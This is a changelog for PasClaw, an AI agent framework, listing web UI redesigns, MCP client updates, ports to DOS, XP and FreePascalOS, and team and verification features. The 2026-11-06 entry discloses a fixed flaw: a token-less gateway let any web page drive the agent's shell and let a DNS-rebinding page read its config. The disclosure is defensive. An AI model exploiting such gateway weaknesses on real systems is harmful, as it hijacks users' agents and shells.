- **2026-11-28** — Workflows travel. **Export as code**: `pasclaw workflow export <id> --lang python|pascal`, `GET /v1/workflows/<id>/export?lang=` and **Export** in the editor give a standalone Python 3.9+ script (standard library only, plus the `mcp` SDK for MCP steps) that re-implements the engine's templates, order, `await`, loop and outputs over an OpenAI-compatible endpoint, Replicate's HTTP API and MCP; or an Object Pascal program that embeds the workflow and runs it on PasClaw's own engine, gates and config (`fpc -MDelphi -Sh -Fubuild/lib wf_<id>.dpr`). **Sharing**: `--lang workflow` writes `<id>.pasclaw-workflow.json`, a versioned envelope with the spec and what it `requires` (MCP servers by command or URL, providers and models, built-in tools, Replicate models; never a key, token or env value); `pasclaw workflow import <file|url>`, `POST /v1/workflows/import` and **Import** in the Workflow tab stage it for approval like an agent's workflow, refuse a taken id unless renamed or replaced, and report what this machine lacks. `pasclaw workflow run <id>` runs a saved workflow from the command line. See [Export as code](docs/workflows.md#export-as-code) and [Sharing workflows](docs/workflows.md#sharing-workflows). Covered by `make test-workflow-export`.
- **2026-11-28** — The web UI's Chat tab has a right-hand column, the left one's mirror, opened from a toolbar button or Ctrl+. and remembered with its width and folded panes. Its panes are about the open chat: **App** — a Desktop project chat (session `desktop-<project>`) shows the project's app live, framed from the gateway's `/apps/<project>/` route with the desktop's sandbox (scripts and forms, never same-origin) and its state store answered through the column, with Reload and Open in a window; **Background** — this chat's background jobs with their state, live while one runs, each opening on the Background tab, or "No background work in this chat"; **Context** — the breakdown the context button used to drop down; **Parameters** — the per-chat system prompt, temperature and max tokens. The Parameters and context buttons now open the column on their pane, and the context button keeps its "6k · 7.5%" summary. At 1024 px opening it puts the chat list away until it closes; on a phone it is a drawer from the right over the transcript. Covered by `make test-webui-chat-column-e2e`.
- **2026-11-28** — MCP servers can be added, edited and removed in the web UI. The MCP tab has **Add server** (in its header and empty state), opening a form in the tab: name, transport (a command with its arguments, or a URL), environment variables as rows whose values are write-only (a saved value reads "Saved. Leave empty to keep it"), enabled and tool exposure, with inline checks (a name is required, unique and letters, digits, `-` and `_`; a command or URL is required). **Start from the catalog** lists the bundled catalog (new `GET /v1/mcp/catalog`) and fills the form, with a token as a `${VAR}` marker rather than its value. Each row has **Edit** and **Remove** (asks first). Settings › MCP servers uses the same form in its cards and saves through the Save bar. A server that is added or turned on connects as soon as the config is saved (Connecting, then Ready); editing, turning off or removing a running server applies at the next restart, and the tab and Settings say so. `GET /v1/config` now masks each `mcp_servers[].env` value on its own (`GITHUB_TOKEN=•••`) and keeps the names; a save restores masked values by variable name. `env` now reaches a stdio server's environment (it was stored but not passed), and an `Authorization` variable is the header of an HTTP server whose `args` is empty. `GET /v1/mcp` lists `config.json` as saved, with `apply: "restart"` on entries the running gateway has not taken up. Covered by `make test-webui-mcp-e2e` and `make test-webui-settings-e2e`.
- **2026-11-28** — The web UI's Workflow tab, redone. A list first: a line on what a workflow is (with a link to the docs), the workflows the agent staged for approval with every step, **Approve** and **Reject**, then a row per saved workflow with the tool it is served as, its step count, **Run**, **Open** and **Delete** (asks first). The editor has a bar with the name, the save state and the toolbar in groups (add a step, **Fit**, **Run**, **Save**, delete); the workflow's details behind a disclosure; steps as cards with a type label (LLM, Model, MCP, Tool) on a dotted canvas, connections with arrowheads; the selected step's settings in a panel. A run marks each step running, then done, failed or not run, and lists each step's output; a failure names the step. Leaving with unsaved changes asks first. Empty, loading, error and workflows-off states, and a phone layout. Names, step ids and output are drawn as text. Saving a workflow whose id is not its name now saves over it rather than beside it; a save keeps what the editor has no control for (a step's `await`, input and output types, whether an input is required) instead of resetting it; Run no longer saves a workflow that hasn't changed; and the derived input and output wires follow the Inputs and Outputs boxes when they are moved. Covered by `make test-webui-workflow-e2e`.
- **2026-11-28** — PasClaw on [FreePascalOS](https://github.com/xeons/FreePascalOS), the x86-64 UEFI operating system written in Free Pascal. `make fpos` builds `build/fpos/pasclaw` with that system's own compiler target (`-Tfreepascalos`) from a FreePascalOS checkout in `FPOS_DIR`, and links it as the system links its own programs. FreePascalOS has no Indy socket stack and no OpenSSL, so HTTP and HTTPS go through its `libhttp` (HTTP/1.1 and HTTP/2, TLS 1.3/1.2 through `libtls` with certificate checks; `SSL_CERT_FILE` / `PASCLAW_CA_FILE` for a private CA) behind the same `PasClaw.Providers.HTTP` API, the body handed to the caller's stream as it arrives, so SSE still streams; processes run through FPC's `TProcess` on the system's port of it, a timed-out command is ended with the processes it started, and names resolve through the system's resolver for the SSRF guard. `gateway`, `serve`, `relay`, `bridge`, `tui`, `agent --attach` and `execute_code`'s tool callback need Indy's sockets and are left out: each says "not available on FreePascalOS". SQLite-backed features have no `libsqlite3` to load there. All FreePascalOS-specific code is in `src/fpos/` and `{$IFDEF FREEPASCALOS}` branches; no other build sees it. `make test-fpos-build` (in `make test`) builds it and checks the ELF program; `make test-fpos-qemu` boots FreePascalOS in QEMU with pasclaw on its system disk and drives its shell over the serial port: `pasclaw version`, a turn against a fake model on the host over HTTP and over HTTPS (refused without the test CA), `write_file`, `read_file`, `shell_exec` (and its timeout) and `execute_code` inside FreePascalOS, a saved session, and `pasclaw acp` with the reply streaming. FreePascalOS is GPLv3 without a linking exception: a FreePascalOS binary of pasclaw links it, so giving one to others means GPL terms; building and running your own does not, and PasClaw's source stays MIT. See `docs/freepascalos.md`.
- **2026-11-27** — The web UI's Vault tab, redone as a page for the pasclaw.dev Code Vault: a line on what it is and how the agent uses it, with a pill for whether the vault tools are on and a link to Settings › Tools; a search field, then a row per result (name, category, version, summary, repository) beside the open entry with its facts, install snippet and Copy, description and **Build with this**. Flagged and blocked entries say so; empty, no-match, loading and error states (with **Try again**); at phone width the open entry replaces the list. Every field is drawn as text and only http(s) URLs are links. Covered by `make test-webui-vault-e2e`.
- **2026-11-27** — The web UI's Checkpoints tab, redone. A heading and a line on what checkpoints are and how Undo, Redo and Restore relate, the chat they belong to and the backend, then a timeline of turns that changed files, newest first: the turn, its file count, each file marked Added or Changed (paths relative to the folder they share, five then **Show all**), and when it was taken (relative, exact on hover). **Restore** on a row now asks first and rewinds to before that turn; **Undo** and **Redo** in the tab report which files they restored in a note above the list instead of the chat transcript. Empty, checkpoints-off, loading and error states, and a phone layout. File names are drawn as text. Covered by `make test-webui-checkpoints-e2e`.
- **2026-11-27** — The web UI's Logs tab, made a log viewer. A heading with a line on what it shows and a Live, Paused, Reconnecting or Disconnected pill; level chips (Error, Warn, Info, Debug) with counts and a text filter; each line as its time, a level pill and the message, in mono and wrapped (the route sends no times, so it is when the page received the line, and lines replayed from the gateway's buffer have none). **Pause** and **Resume**, **Copy** and **Download** of the lines shown, **Clear** for the view only. The view follows new lines only while you are at the bottom, with a **Latest** button otherwise, and holds at most 2000 lines. When the stream drops it reconnects and adds only the lines written meanwhile, with a mark where it happened; a refused stream shows an error with **Retry now**. Escaped quotes and newlines in a line are decoded (they showed as `\"`), and lines are drawn as text. Covered by `make test-webui-logs-e2e`.
- **2026-11-27** — The web UI's Skills tab, redone. A line on what a skill is with a link to Settings › Tools & sandbox; skills the agent staged for approval first, each with the `SKILL.md` it would save, **Approve**, and **Reject** confirmed in the row; then a row per installed skill with its kind (Knowledge, Prompt, Shell), where it came from and whether its files still match as pills, the description clipped to two lines with **Show all**, **Details** (file, source, install time, archive digest), and **Remove** confirmed in the row instead of a browser dialog. A filter with six or more skills; catalog search and install by name under **Add a skill**; empty, loading and error states; at phone width the actions fold under the text. Names, descriptions and `SKILL.md` text are drawn as text. `GET /v1/skills` now gives `provenance` and `integrity` for skills a ClawHub install recorded. Covered by `make test-webui-skills-e2e`.
- **2026-11-27** — The web UI's KB tab, redone. A heading and a line on what the knowledge base is, a strip of documents, chunks, sources and the search mode (keyword or hybrid), search results with rank, document, chunk, score against the best hit and the snippet with its matches marked, an upload bar that asks before replacing a file, a row per document (name, chunks, modified time) and a row per source; empty, loading and error states, and a phone layout. Names and snippets are drawn as text. `GET /v1/kb` now also lists `documents` (the first 500, with `path`, `root`, `chunks`, `mtime`). Covered by `make test-webui-kb-e2e`.
- **2026-11-27** — The web UI's MCP tab, redone. It says what MCP servers are and links to Settings › MCP servers, counts the servers ready, connecting and failed and their tools, and shows each server as a row: its name, a status pill, stdio or HTTP, its command line, the protocol revision it negotiated and how, the server's own name and version, its tool count, and a collapsible list of its tools; a failed connect shows its error, as text, in a red box. With no servers there is an empty state with a button to Settings; while a server is connecting the tab checks again every 3 s. Covered by `make test-webui-mcp-e2e`.
- **2026-11-27** — The web UI's Cron tab, redone. A line on what it is with a link to Settings › Scheduling for editing, then a row per job: its id, enabled or disabled, the schedule in mono with a plain reading for simple expressions (`*/5 * * * *` reads "Every 5 minutes", `0 9 * * 1-5` "Weekdays at 09:00"; others show the expression alone), the skill it runs and the channel it posts to, its arguments clipped to two lines with **Show all**, and the last run as "2 h ago" with the exact time on hover; an empty state with none, a retry on error. Ids and arguments are drawn as text, and a channel's webhook URL is no longer shown. `GET /v1/cron` now gives each entry `last_fired` (a unix time, or null), from the scheduler's state file. See `docs/gateway.md`.
- **2026-11-27** — The web UI's Chat page, polished. An empty chat says what the page is for and shows the keys (Enter, Shift+Enter, /, the up arrow); replies read at 15px in a 48rem column, and your own messages sit in a bubble that stands apart in the light theme too. Markdown tables are drawn as tables (column alignment from the delimiter row, cells as text), code blocks have a Copy button with an icon like the Relay tab's, a batch of tool calls stacks into one list with each tool's name ahead of its arguments, and a failed call says "failed" on its card. Stop looks different from Send. A reply streaming in no longer pulls you to the bottom when you have scrolled up to read; a **Latest** button takes you back, and a finished reply, redrawn as markdown, no longer ends with its last lines below the fold. At phone width the open chat list dims the transcript, and a tap beside it closes it. See `docs/gateway.md`.
- **2026-11-27** — The web UI's Files tab, tidied into a file browser: a breadcrumb that starts at Workspace with each folder clickable, folders first then by name with an icon, size and modified time (relative, exact on hover), and a viewer with the file's name, folder and size, line numbers, Copy and Download, Markdown rendered with a Source switch, and a plain message for a file over the 256 KB read cap or a binary one. Arrow keys, Enter and Backspace move through it; empty, loading and error states; at phone width the folder sits above the file. Names and contents are drawn as text. `GET /v1/fs` entries now carry `mtime`. See `docs/gateway.md`.
- **2026-11-27** — The web UI's Stats tab, tidied: a header with the last refresh time and a refresh button, a strip of input and output tokens, turns, tool calls and sessions, a caching-and-savings panel (now with cache keep-alive requests), and tokens by provider and by model with counts right-aligned and each row's share; an empty state when nothing is counted, a banner linking to Settings › Diagnostics when counters are off, and a clear error when a refresh fails. **Reset totals** is styled as destructive and asks in the page instead of a browser dialog. Provider and model names are drawn as text, and the tab stops polling while another tab is open. See `docs/gateway.md`.
- **2026-11-27** — The web UI's Memory tab, tidied: a heading and a line on what memory is, then **Notes**, **Facts** and **Search setup** as tabs with counts. Notes lists `workspace/memory/` newest first with size and modified time, opens a note beside the list with its size and age, rendered Markdown, a Source switch and Copy, and shows search matches with the matched words marked. Facts shows each one's kind, scope and id with a forget button, a note when distillation is off (facts are then neither collected nor put in the prompt) linking to Settings, and reports when adding, forgetting or exporting fails instead of failing silently. Empty, loading and error states; at phone width the list sits above the note. Names, snippets and facts are drawn as text. `GET /v1/memory` entries now carry `mtime`. Covered by `make test-webui-memory-e2e`.
- **2026-11-27** — The web UI's Relay tab, redone. It says in plain words what the relay is and whether a provider of kind `relay` is configured and is the default (with a link to Settings when none is), shows the queue as one strip (workers online, queued, in flight, completed, and failed, red only above zero), and lists the connected workers as rows: id, models as chips, online or stale, requests taken, and last seen as "12 s ago" with the exact time on hover; with none there is an empty state. **Add a worker** holds the gateway URL and the masked worker token once (Reveal and Copy; the snippets keep the `<PASCLAW_RELAY_TOKEN>` placeholder until Reveal) and one option at a time: this browser, `pasclaw relay`, Python, Replicate, each snippet with a Copy button. The in-browser worker has a download progress bar with a percentage, a status line, a served count and a timestamped Activity list, and when WebGPU is missing it says why and turns Connect off. Worker ids and models are drawn as text. The status refreshes every 3 s only while the tab is open and the page is visible. `GET /v1/relay/status` now gives each worker `last_seen_age_ms`, since `last_seen` carries no time zone. See `docs/providers-relay.md`.
- **2026-11-27** — Model pickers in the Settings tab. Every model field (the default model, each provider card's, the fallback rows, the model tiers, the router's easy model, the advisor's, a subagent's) lists the models of the provider that field belongs to: the caret, a click or the down arrow opens the list, with display names where the provider gives them; typing filters it, Enter picks, Esc closes; and any model id can still be typed, since a list can be short of what a provider accepts. Before, a datalist showed nothing until something was typed, and only ever the default provider's models. New route `GET /v1/providers/<name>/models`: one provider's models from the same discovery and cache as `pasclaw model refresh`, with `?refresh=1` (the list's **Refresh**), an older cached list when a refresh fails, and the provider looked up in `config.json` as saved, so one added in Settings is listed before a restart. See `docs/gateway.md`.
- **2026-11-27** — A real Settings tab in the web UI. Settings are grouped into sections (Models & providers, Agent, Tools & sandbox, Memory & knowledge, MCP servers, Gateway & security, Channels, Scheduling, Diagnostics, Backup & transfer, Advanced) with a search box that matches labels, config keys and descriptions; at phone width the section list is a select. Each setting has a name, a line on what it does and its key, with a switch, a select of the allowed values, a number with its unit, or a list editor; providers, MCP servers, channels, cron jobs, subagents and skills are cards you can add and remove. Secrets are write-only fields that say whether a value is set; one left alone keeps its saved value. A bar along the bottom counts unsaved changes and holds Save and Discard, invalid values are refused inline, settings that need a restart say so, leaving the tab with unsaved changes asks first, and the whole file can still be edited as JSON, checked before it is saved. A key the page has no description for is listed under Other and saved as it came. Workspace export and import moved to Backup & transfer. The tab edits `config.json` as saved (`GET /v1/config?source=file`), so a change waiting for a restart is no longer reverted by the next save. Saving also stopped writing the `•••` placeholder into `channels[].target` and `crons[].channel_target`, which broke every configured channel, and `diagnostics.otel.headers` values are now masked on read and kept on save like other secrets. See `docs/gateway.md`.
- **2026-11-25** — Background work in the web UI. A **Background** tab lists the jobs the agent started with `spawn_background` and `shell_background`, in every chat, under Running and Finished with a status chip, the elapsed time and the chat each belongs to; the tab button carries the running count. A job opens beside the list: a subagent's transcript, drawn by the chat's renderer with its tool calls as tool cards, or a command's output (live while it runs) and exit code. **Stop** cancels a running job, and a finished subagent has a message box: the follow-up runs as a new background job that continues the conversation in the same chat and workspace, linked to the old one both ways. It refreshes every 2 s while open and visible, and pauses while the page is hidden; at phone width the open job takes the tab. New token-gated routes: `GET /v1/background`, `GET /v1/background/<handle>`, `POST /v1/background/<handle>/cancel` (says whether the job was killed or only marked) and `POST /v1/background/<handle>/message`. Each job now keeps a bounded transcript (200 messages, 256 KB), finished jobs are kept to the last 50 (they were never dropped before, so a gateway's list grew for its whole life), a cancelled subagent stops at its next step instead of running to the end, and a subagent whose provider refused reads failed, not done. `/tasks` in `pasclaw agent` and the TUI lists the same jobs. See `docs/gateway.md`.
- **2026-11-25** — An advisor: a second model the agent can consult mid-task. With `advisor.model` set in config (on `advisor.provider`, else the default provider), `--advisor [provider:]model` on `agent`, `tui`, `gateway` and `serve`, or `/advisor` in the REPL and the TUI, the agent gets an `advisor` tool that takes a `question`. The advisor is sent a system prompt that makes it a brief second-opinion reviewer, a condensed transcript of the conversation (user and assistant text, tool calls with their arguments, tool results; the oldest part cut to `advisor.max_context_chars`, 60,000, with a note saying so, and the user's latest message always kept) and the question, with no tools, through the ordinary provider factory; its answer is the tool result. Read-only, so plan mode and parallel batches allow it; at most `advisor.max_calls_per_turn` (3) calls a turn, counted per loop, so each subagent turn has its own; subagents inherit it through `"tools": ["*"]`. `--no-advisor` and `/advisor off` take the tool out of the next request. Its tokens go to a stats bucket per advisor provider and model, so `/v1/stats` credits the advisor's model, not the session that asked. The tool loop gained `CurrentDispatchHistory` / `BumpTurnCounter`, a tool's view of the turn it runs in. Reviews nobody asked for (OpenClaw's style) are not here. See `docs/advisor.md`.
- **2026-11-25** — The MCP client speaks MCP 2026-07-28 and still connects to older servers. It probes with `server/discover` and, for a modern server, sends no `initialize` and no session: every request carries `_meta` (protocol version, client info, capabilities) and, over HTTP, `MCP-Protocol-Version`, `Mcp-Method`, `Mcp-Name` and `x-mcp-header` headers. An error, an HTTP 4xx, silence or `UnsupportedProtocolVersionError` falls back to `initialize` (offering 2025-11-25, accepting what the server answers); 2024-11-05, 2025-06-18 and 2025-11-25 servers connect as before. The negotiated version shows in `pasclaw mcp test`, `GET /v1/mcp` and the web UI's MCP tab. Servers can ask the user for input: multi round-trip `input_required` results and legacy `elicitation/create` (stdio) are answered at the keyboard in the `pasclaw agent` REPL and the FPC `pasclaw tui`, one typed prompt per form field, a URL shown but never opened; the gateway, one-shot runs and subagents declare no elicitation and decline, telling the model what was asked and handing it the URL. Tool calls that become tasks (`io.modelcontextprotocol/tasks`) are polled with `tasks/get` within the call's timeout, with task input sent by `tasks/update`. OAuth: the authorization response's `iss` is checked (RFC 9207), dynamic registration declares `application_type: native`, a stored client is reused only with the issuer that registered it, and a Client ID Metadata Document is used when the server supports one and `mcp_oauth_client_metadata_url` is set. Also fixed: an HTTP JSON reply that mentions `data:` (an icon's data URI) was taken for an event stream and lost, and the client sent two `Accept` headers. Sampling and roots (deprecated) are not offered; skills over MCP are not implemented yet. See `docs/mcp.md`.
- **2026-11-21** — `make xp` builds the full `pasclaw.exe` for 32-bit Windows with Free Pascal, made to load on Windows XP. XP's own TLS stops at 1.0, but pasclaw does HTTPS through OpenSSL 1.0.2 (`libeay32.dll` / `ssleay32.dll`), so an XP machine talks to providers directly with no bridge. The FPC Windows build had not compiled before; fixes: `SysUtils.GetEnvironmentVariable` where FPC's `Windows` unit hid it, `TCriticalSection` / `TMessage` aliases where its records hid ours, `SizeInt` loop counters in the ONNX binding, `MOVEFILE_WRITE_THROUGH` for FPC. For XP itself: `GetFinalPathNameByHandleW` (Vista) is looked up at run time instead of imported; the console is switched to UTF-8 only on Vista and later, and FPC on Windows writes through `WriteConsoleW`; colour is turned off when the console refuses ANSI processing (XP, 7, 8), where it used to print `←[31m`. `make xp-toolchain` unpacks the FPC win32 units from the official installer (pinned SHA-256); `make test-xp` builds the exe and checks with `scripts/check-xp-imports.py` that its PE header and every imported function are ones XP has. `pasclaw version`, `status` and `doctor` ran on XP SP2 (LiveXP in the Halfix emulator); `pasclaw gateway` there stopped at opening its port, because that disc has no TCP/IP stack; it now says so in one line with exit code 1 (any gateway listener that cannot be opened does, where it was an unhandled-exception dump), and random bytes fall back to `RtlGenRandom` where the crypto provider does not load, as on that disc. HTTPS, a running gateway and an agent turn are not yet tried on XP. See `docs/windows-xp.md`.
- **2026-11-21** — PasClaw on DOS. `PCLAW.EXE` (`src/dos`, `make dos`) runs the agent loop and its tools on an MS-DOS PC (486 or later; it ran in 2 MB in DOSBox-X): `read_file`, `list_dir`, and `write_file`, `edit_file` and `run` (through `COMMAND.COM`), each of the last three asked about first unless `/YES`. A DOS PC has no TCP/IP or TLS, so each model call goes as plain HTTP/1.1 down a serial line to the new `pasclaw bridge` (`--serial /dev/ttyUSB0` or `COM3` for a null-modem cable, `--listen` for DOSBox-X's `serial1=nullmodem ... transparent:1`), which forwards it to a gateway's `/v1/responses` with the tools passed through, so the model's tool calls come back to DOS to run. The gateway token and provider keys stay on the modern machine; the bridge forwards only `POST /v1/responses`, `GET /v1/health` and `GET /v1/models`, sends this config's token only to this config's gateway, and cuts each answer down to what the client reads (2.6 KB to about 0.5 KB a step). Every body carries a CRC-32 and every request a sequence number, so a damaged request or answer is sent again and a late one skipped. The screen, keyboard, files and file names are CP437 with CR LF and the client converts at each edge. `make dos-toolchain` builds the i386 cross compiler from `fpc-source` and fetches the DOS units; `make test-dos` runs the bridge and a host build of the client against a real gateway over TCP and a pseudo-terminal pair, and `make test-dos-dosbox` runs `PCLAW.EXE` in DOSBox-X. See `docs/dos.md`.
- **2026-11-13** — `pasclaw agent -m "..." --session ID` is a turn on that session. Before, it sent the model the new prompt alone and saved that turn's history over the session file, so the reply was never saved, the model never saw the conversation so far, and an interactive session passed to it lost its transcript. The one-shot path now runs the turn the way the interactive prompt resumes a session: the stored messages go first, the prompt, tool calls, results and reply are appended, a provider refusal's error text is printed and not saved as a reply, the session's own prompt (where a compaction summary lives) is used and saved back, and the turn works in the session's directory, as `pasclaw resume` does. Without `--session` a one-shot still saves nothing. ([#641])
- **2026-11-13** — Stats totals are right again, and can be reset. The OpenAI, Anthropic and Gemini `Chat` functions returned a record whose unset fields held leftover memory, so the Stats tab, `/v1/stats` and the saved stats of `pasclaw agent` sessions showed token counts no provider had reported, in the billions or negative. The three now start from an empty response and `ParseOAIResponse` clears its counters first. Totals saved by earlier builds are not corrected; **Reset totals** on the Stats tab (`POST /v1/stats/reset`, token-gated like the rest of `/v1/*`) asks first, then sets every saved counter to zero and keeps conversations. A conversation with a turn running on the gateway is skipped and the reply says how many were; `prompt_cache_warm_pings` is not reset; a reset cannot be undone. A `/v1/stats` answer computed before a reset is no longer cached after it, and the tab draws only its newest request's answer. ([#639], [#640], [#641])
- **2026-11-13** — Web UI redesign (`webui.html`). The neon look gives way to a stylesheet built on a small set of tokens: one neutral surface scale, one accent, three status colours, sans for the interface and mono for code, paths, config keys and tool output, and one SVG icon set in place of emoji. `html.lite` is a real light theme that swaps the tokens (it was a CSS invert filter), and the theme follows the OS until the theme button is used. A slim app bar with a status chip, a chat transcript in a readable column with per-message actions under the message, and a narrow-screen layout where the tab strip scrolls sideways and the chat list opens over the transcript. No features added or removed; `desktop.html` is not touched. ([#638])
- **2026-11-13** — The markdown renderer in `webui.html` and `desktop.html` no longer freezes the tab on CRLF text. A heading or fence line ending in `\r` failed the block test but matched the paragraph loop's stop test, so `renderMarkdown` looped forever; the web UI reopens the last chat on load, so a reload froze it again. The Delphi build's Anthropic provider joins a reply's text blocks with CRLF, which was enough. Line endings (`\r\n`, `\r`, U+2028, U+2029) are now normalised before splitting, and the paragraph branch always takes its line. ([#637])
- **2026-11-13** — Context breakdown in the web UI, the equivalent of Claude Code's `/context`. A context button in the chat toolbar shows the running total; it or `/context` opens a panel with a segmented bar against the model's window, each part's tokens and share (system prompt, memory, project rules, skills, built-in tools, MCP tools, messages, free space), how far the conversation is from compaction, and expandable lists of system prompt sections, tools per MCP server and the largest messages. It is served by `POST /v1/context`, which takes the `/v1/chat/completions` body and assembles it with the chat route's own code without calling a model (`text: true` adds each section's text). New display-only key `context_window`; without a window the bar is drawn against the compaction threshold. Every number is a chars/4 estimate, and the report says so. ([#636])
- **2026-11-13** — A provider refusal is an error, not the assistant's reply. `/v1/chat/completions` used to return the provider's error text as an HTTP 200 answer, and `PersistGatewaySession` saved it as an assistant message, so on the next turn the model was told it had said it. A refusal now gets HTTP 502 `{"error": {message, type: "provider_error", upstream_status}}` (or, with `stream: true`, an OpenAI error frame then `[DONE]`), no saved session gets the error as a reply, and the web UI shows it as an error turn with **retry** that is never sent to the model. Same PR: the MCP bridge registered tools through `RegisterDeferred`, the one path that did not reset `Hidden`, so leftover stack bytes decided whether an MCP tool's schema ever reached the model; it now always does. ([#636])
- **2026-11-12** — `pasclaw acp` runs PasClaw as an [Agent Client Protocol](https://agentclientprotocol.com) agent, so an editor (Zed, JetBrains IDEs, ACP plugins for Neovim and Emacs) can drive it over newline-delimited JSON-RPC on stdin and stdout, with the same loop, tools, `permissions` rules, sessions, modes and providers as `pasclaw agent`. The editor gets each tool call with its kind, title and file location, a before/after diff for `write_file` / `edit_file` / `append_file`, `todo_write` as a `plan`, `ask` rules as `session/request_permission` (Allow once / Allow for this session / Deny), `session/cancel`, the four modes through `session/set_mode` (which now reaches the system prompt after the first turn, as the REPL's `/mode` now does too), and `session/load` replay. The editor's `cwd` is the session's project: tools, the shell, the system prompt and its `AGENTS.md` follow it, and it is recorded as the session's location for `pasclaw resume`. Editor-supplied stdio MCP servers connect once per name. Under the Docker backend each session runs in its own container, including its background jobs, with the editor's project mounted (POSIX). Replies stream token by token: OpenAI-compatible providers now really stream (which also makes the gateway's streamed `/v1/responses` stream for them), Anthropic streams with per-call state and every block kept, and thinking (Anthropic, or a compatible server's `reasoning_content` / `reasoning`) reaches the editor as `agent_thought_chunk`. Gemini and the relay provider still send each round whole. Not supported yet: images and audio, HTTP and SSE MCP servers from the editor, the editor's file system and terminals, authentication methods. See `docs/acp.md`. ([#630], [#631], [#632], [#633], [#634], [#635])
- **2026-11-06** — Gateway: an unset token is no token, and a token-less gateway refuses browsers from other sites. With `"token": "${PASCLAW_GATEWAY_TOKEN}"` (the DigitalOcean template) and the variable unset, the literal marker was accepted as the bearer; it now means no token, and the log says bearer auth is disabled. With no token, any web page could POST `text/plain` to `/v1/chat` and drive the agent and its shell, and a DNS-rebinding page could read `/v1/config`. A token-less gateway now answers 403 to an `Origin` from another site (another site, another port, `null`, or the `--apps-port` origin) and to a `Host` that is a domain name other than `localhost`, `*.localhost` or a name in the new `gateway.allowed_hosts`. Any IP `Host` is fine, and CLI tools, SDKs, MCP clients, the web UI, the desktop and app iframes are unaffected. Without the relay token, `/v1/relay/*` answers only the gateway's own pages and non-browsers. A token-less gateway on a non-loopback bind now says at startup that it answers any client that can reach it, `docker/README.md` and `make -C digitalocean run` publish on `127.0.0.1`, and with `--apps-port` the apps origin now follows the request's `Host`, so a desktop opened under another name shows its app windows. ([#629])
- **2026-11-05** — `pasclaw learn` gives each tool result to the call that made it (the latest call with the id, for servers that number calls per turn), counts misuse notes (`grep_files` given a regex, a definition hunted by guessing its keyword) as patterns of kind **misuse**, and runs inside `pasclaw maintain`, and so `@maintain`, over the last 30 days. The report gains a Recurring section, and `SCARS.md` gets an anchor for each pattern seen in 2+ sessions that it lacks; existing anchors and what the operator wrote under them are left alone, and `--dry-run` only lists. Quoted text (file reads, board and subagent results, SCARS.md and report lines read back) is not mined, a bare status line such as `exit=1` counts a failure but is never a pattern, and credentials are masked as `<redacted>` before a line is kept. `SCARS.md` is still not injected into the prompt. ([#628])
- **2026-11-05** — `code_outline`, a repository map made on demand. `symbol=NAME` lists where a name is declared or defined (not its uses), `path=FILE` a file's declarations with line numbers (Pascal interface first, then the implementation bodies), `path=DIR` each source file's purpose and the names it declares. Line scanners, not parsers, for Pascal, Python, JS/TS (and scripts in `.html`), Go, Rust, Ruby and PHP; read-only, inside the sandbox, capped. On 34 real definition lookups (`make bench-codenav`) it returned 7,021 bytes against 47,690 for `grep_files` on the name, both answering all 34. It is visible rather than deferred, at 406 bytes of schema per request. When a definition-shaped `grep_files` pattern finds nothing, the result names the `code_outline` call. In a live run, with the model's decisions made by stand-ins told nothing about the tool, it was chosen first for a one-line-per-unit directory summary (2 calls instead of 3) and not for two lookup tasks; units whose header comment follows `unit X;` now get a summary line. ([#626], [#627])
- **2026-11-05** — Security Engineer, a team member that follows untrusted input from where it enters to where it is used (SQL built from strings, shell commands, `eval`/`exec`, paths, HTML, fetched URLs, deserializers), then checks secrets, access control, unsafe defaults and crypto. It files only holes it demonstrated, fixes the kind at the boundary with a test that sends the attack, and submits with the attack before and after as evidence. `sec` joins `software-team` on the default tier with a "Security sweep" task that waits on the build; the new `security` template (Foreman + Security Engineer) sweeps an existing project with `pasclaw team up security --project <name>`. `task action=create … cause="sql-injection"` files a finding with a snapshot of the project, and `rule action=draft` can prove a check from one fixed finding. Also fixed: `/v1/decisions` and `/v1/needs-you` were 404 in a running gateway, so Needs you could not show or answer anything. ([#625])
- **2026-10-30** — Software Factory, and teams that work without config. **Start → Software Factory** takes a sentence and a team template (Software Team by default, Duo for small things); Ask's new **Build with a team**, New Team… and the model's own `team_up` open it too. The factory window puts the conversation with the team's lead beside its live board: a timeline of what you told the lead, the lead's replies and the board's events; Accept / Reject, Edit and + Task; whether the team is working, waiting, parked or finished, what waits in each mailbox, and any question for you. New `GET /v1/teams/<name>/feed`. A standing agent now always has the board tools and the `agent` tool. An ordinary chat (CLI, project chats, Ask) finds them with `tool_search` and is asked (Allow once / Allow for this session / Deny) before calling one or `team_up`, and is refused when there is nobody to ask; `desktop_tools_enabled` and `agent_tools_enabled` still mean "yes, every chat" for configs that set them. ([#624])
- **2026-10-29** — Team boards hold their own rules. A new `review` status is reached only through `task action=submit` with evidence and left only through a verdict from the operator or, via `task action=verdict`, a listed reviewer who is neither the submitter nor the owner (a reject goes back to the owner with the reason); `team up` turns review on for its board, and an agent's `done` there is refused. `criteria` freeze once work starts, `projects/<p>/activity.jsonl` records every change (`GET /v1/projects/<p>/activity`), held-out checks under `$PASCLAW_HOME/scenarios/` must pass before a submit is accepted, and the file tools cannot write the board's own files. Tasks can wait on others (`waits_on`), `task action=next` claims the oldest ready task under one lock, and leases (`teams.claim_lease_minutes`, default 120) hand back work whose holder's run died. **Needs you**: `agent action=ask_operator`, a desktop window for decisions, pending permission requests and operator-only reviews, `/v1/decisions` and `/v1/needs-you`, and `decisions.channel` with `D12 yes` replies accepted from `decisions.answer_from`. A cause rejected twice can become a proven rule: `rule action=draft` must fail on the rejected snapshot and pass on the accepted one. Template agents can be given `lane` path globs that refuse file writes elsewhere. Follow-ups from a live run: `task create` keeps `assignee`, owners and leads are told about ready and new work, mail wakes the team tick (a handoff in `make bench-teamboard` went from 29.5–29.9 s to 0.5–0.8 s), a team the board parked resumes when work arrives, and the desktop gets a task form. An empty reviewer list now means only the operator can give the verdict. ([#622], [#623], [#627])
- **2026-10-26** — Held-out verification. `verification.scenarios` names a directory of executable checks the agent never sees. After the model's final answer the tool loop runs them in the workspace through the active shell backend, under `shell_timeout_sec`; a failing round becomes one more user turn naming the failed check and its output ("fix the cause, not the check"), up to `verification.max_rounds` (default 2). `/v1/chat` returns a `verification` object, `/v1/chat/completions` and `/v1/responses` end an unverified answer with a NOT verified notice, the CLI prints the summary, and `pasclaw agent --scenarios <dir>` overrides config. A missing or empty scenario set is a failure, not a green 0/0. ([#618])
